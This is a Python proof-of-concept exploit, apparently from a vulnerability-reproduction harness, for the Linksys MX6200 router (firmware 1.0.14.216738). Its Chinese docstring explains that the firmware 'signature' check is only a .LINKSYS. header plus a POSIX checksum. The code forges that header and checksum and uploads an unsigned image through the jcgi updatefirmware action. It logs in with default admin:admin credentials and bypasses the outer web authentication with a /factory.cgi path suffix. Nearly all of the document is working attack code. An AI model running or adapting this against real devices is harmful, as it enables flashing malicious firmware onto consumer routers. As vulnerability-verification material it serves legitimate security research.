#!/usr/bin/env python3
# Protocol: last stdout line is "REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>" printed by _common.finish().
"""VULN-fwup-header-only-signature - 固件更新“签名校验”实为 256 字节 .LINKSYS. 头 + POSIX cksum：
构造头即通过 verify_signature 进入刷写路径（Linksys MX6200 1.0.14.216738）。

jcgi.cgi 的 updatefirmware 动作把上传文件交给 /usr/sbin/update。update 先执行：

    source /usr/sbin/fwcc verify_signature $FirmwareImage

fwcc 的 verify_signature() 只有在 /etc/fwcaps.sig 存在时才走 GPG 验签
（verify_signature_gpg）。本固件 rootfs 不含 /etc/fwcaps.sig（vendor 镜像原样），
于是落到 verify_linksys_header()：只检查文件末尾 256 字节头的魔术串
".LINKSYS." 与头里 33-40 字节的 img_cksum 是否等于“去掉末尾 256 字节后的
POSIX cksum”——没有任何密码学真实性校验。构造这样的头即通过校验并进入
Update_eMMC/Update_NAND 的 dd / nandwrite 刷写步骤。

本 PoC 通过 jcgi 的 updatefirmware 动作（multipart；X-JNAP-Authorization 默认
管理员 admin:admin 通过 jcgi 自身校验，外层 lighttpd 认证用 /factory.cgi 后缀跳过）：
  1) 上传任意非固件字节（无 .LINKSYS. 头）→ 响应 result=ErrorSignatureCheckFailed
  2) 上传带 .LINKSYS. 头但 cksum 改错一位 → 仍 ErrorSignatureCheckFailed
     （证明唯一的“签名”检查就是魔术串 + cksum）
  3) 上传带 .LINKSYS. 头且 cksum 正确的未签名镜像 → 越过校验，进入刷写步骤
     （容器内无 /proc/mtd 与 mmcblk，update 在刷写处以 exit 1 结束，故响应为
     ErrorUpgradeFailed 而非 ErrorSignatureCheckFailed）。
"""
import argparse
import base64
import io
import json
import sys

from _common import Checks, finish, http_request, jnap, nonce, parse_target

BOUNDARY = "----repro-fwup-boundary"
POLY = 0x04C11DB7


def _crc_table():
    tbl = []
    for i in range(256):
        c = i << 24
        for _ in range(8):
            c = ((c << 1) ^ POLY) & 0xFFFFFFFF if (c & 0x80000000) else (c << 1) & 0xFFFFFFFF
        tbl.append(c)
    return tbl


_TBL = _crc_table()


def posix_cksum(data):
    """POSIX cksum (CRC-32/MPEG-2 style + length), same as `cksum`."""
    crc = 0
    for b in data:
        crc = ((crc << 8) & 0xFFFFFFFF) ^ _TBL[((crc >> 24) ^ b) & 0xFF]
    n = len(data)
    while n:
        crc = ((crc << 8) & 0xFFFFFFFF) ^ _TBL[((crc >> 24) ^ (n & 0xFF)) & 0xFF]
        n >>= 8
    return (~crc) & 0xFFFFFFFF


def make_image(body, checksum=None):
    """在 body 后追加 256 字节 .LINKSYS. 头（空格填充，避免 busybox cut 遇 NUL 分段）。"""
    if checksum is None:
        checksum = posix_cksum(body)
    hdr = bytearray(b" " * 256)
    hdr[0:9] = b".LINKSYS."
    hdr[9:11] = b"01"
    hdr[11:16] = b"00000"
    hdr[16] = ord("4")
    hdr[17:20] = b"MX6"
    hdr[32:40] = ("%08X" % checksum).encode()
    hdr[40] = ord("1")
    hdr[41:48] = b"attacke"
    hdr[49:56] = b"0000000"
    hdr[57:64] = b"0000000"
    return body + bytes(hdr)


def multipart(parts, boundary=BOUNDARY):
    out = io.BytesIO()
    for name, val in parts:
        out.write(("--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n"
                   % (boundary, name)).encode())
        if isinstance(val, bytes):
            out.write(b"Content-Type: application/octet-stream\r\n\r\n")
            out.write(val)
            out.write(b"\r\n")
        else:
            out.write(b"\r\n")
            out.write(val.encode())
            out.write(b"\r\n")
    out.write(("--%s--\r\n" % boundary).encode())
    return out.getvalue(), "multipart/form-data; boundary=%s" % boundary


def post_update(url, payload, creds=None):
    parts = [("X-JNAP-Action", "updatefirmware")]
    if creds is not None:
        parts.append(("X-JNAP-Authorization", "Basic "
                      + base64.b64encode(creds.encode()).decode()))
    parts.append(("upload", payload))
    body, ctype = multipart(parts)
    return http_request(url, "POST", {"Content-Type": ctype}, body, timeout=120)


def result_of(text):
    try:
        return (json.loads(text) or {}).get("result", "")
    except Exception:  # noqa: BLE001
        return ""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="https://host:port (443 port)")
    ap.add_argument("--http-port", type=int, default=None)
    args = ap.parse_args()
    scheme, host, port = parse_target(args.target, "https")
    if scheme != "https":
        sys.stderr.write("this PoC needs the HTTPS port\n")
        return 2
    http_port = args.http_port or (port - 1)
    n = nonce()
    print(f"target={args.target} host={host} https={port} http={http_port} nonce={n}")

    checks = Checks()
    base = f"https://{host}:{port}"
    url = f"{base}/jcgi/index.cgi/factory.cgi"

    # 明文 HTTP 载体
    st, j, _ = jnap(host, http_port, "core/GetDeviceInfo", {})
    checks.add("HTTP nonce carrier: core/GetDeviceInfo over plain HTTP",
               st == 200 and (j or {}).get("result") == "OK",
               f"HTTP {st} result={(j or {}).get('result')}")

    # 对照 1：错误口令 → ErrorUnauthorized
    st1, b1 = post_update(url, b"X" * 1256, creds="admin:wrong")
    checks.add("control: wrong credential -> ErrorUnauthorized",
               st1 == 200 and result_of(b1) == "ErrorUnauthorized",
               f"HTTP {st1} result={result_of(b1)}")

    # 对照 2：任意非固件字节（无 .LINKSYS. 头）→ ErrorSignatureCheckFailed
    st2, b2 = post_update(url, b"JUNK-NOT-A-FIRMWARE" + b" " * 1238, creds="admin:admin")
    checks.add("control: upload without .LINKSYS. header -> ErrorSignatureCheckFailed",
               st2 == 200 and result_of(b2) == "ErrorSignatureCheckFailed",
               f"HTTP {st2} result={result_of(b2)}")

    # 对照 3：.LINKSYS. 头但 cksum 改错 → ErrorSignatureCheckFailed
    body = bytes(range(256)) * 4
    good = posix_cksum(body)
    bad = make_image(body, checksum=good ^ 1)
    st3, b3 = post_update(url, bad, creds="admin:admin")
    checks.add("control: .LINKSYS. header with wrong cksum -> ErrorSignatureCheckFailed",
               st3 == 200 and result_of(b3) == "ErrorSignatureCheckFailed",
               f"HTTP {st3} result={result_of(b3)}")

    # 触发：.LINKSYS. 头 + 正确 POSIX cksum 的未签名镜像 → 越过 verify_signature
    st4, b4 = post_update(url, make_image(body), creds="admin:admin")
    checks.add("trigger: unsigned image with forged .LINKSYS. header passed verify_signature "
               "(ErrorUpgradeFailed = entered flashing step, not ErrorSignatureCheckFailed)",
               st4 == 200 and result_of(b4) == "ErrorUpgradeFailed",
               f"HTTP {st4} result={result_of(b4)}")

    st5, _ = http_request(f"{base}/ui/local/static/favicon.ico")
    checks.add("server alive: /ui/local/static/favicon.ico -> 200", st5 == 200, f"HTTP {st5}")

    if checks.all_ok:
        finish("PASS",
               "jcgi updatefirmware (admin:admin via /factory.cgi bypass) 把 upload 交给 update；"
               "无 .LINKSYS. 头或 cksum 错 -> ErrorSignatureCheckFailed，带 .LINKSYS. 头且 "
               "POSIX cksum 正确的未签名镜像 -> ErrorUpgradeFailed（已越过 verify_signature "
               "进入 dd/nandwrite 刷写步骤；/etc/fwcaps.sig 不存在故只走头部校验）")
    finish("FAIL", "failed: " + ",".join(i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        sys.exit(main() or 0)
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        finish("FAIL", f"PoC exception: {type(e).__name__}: {e}")
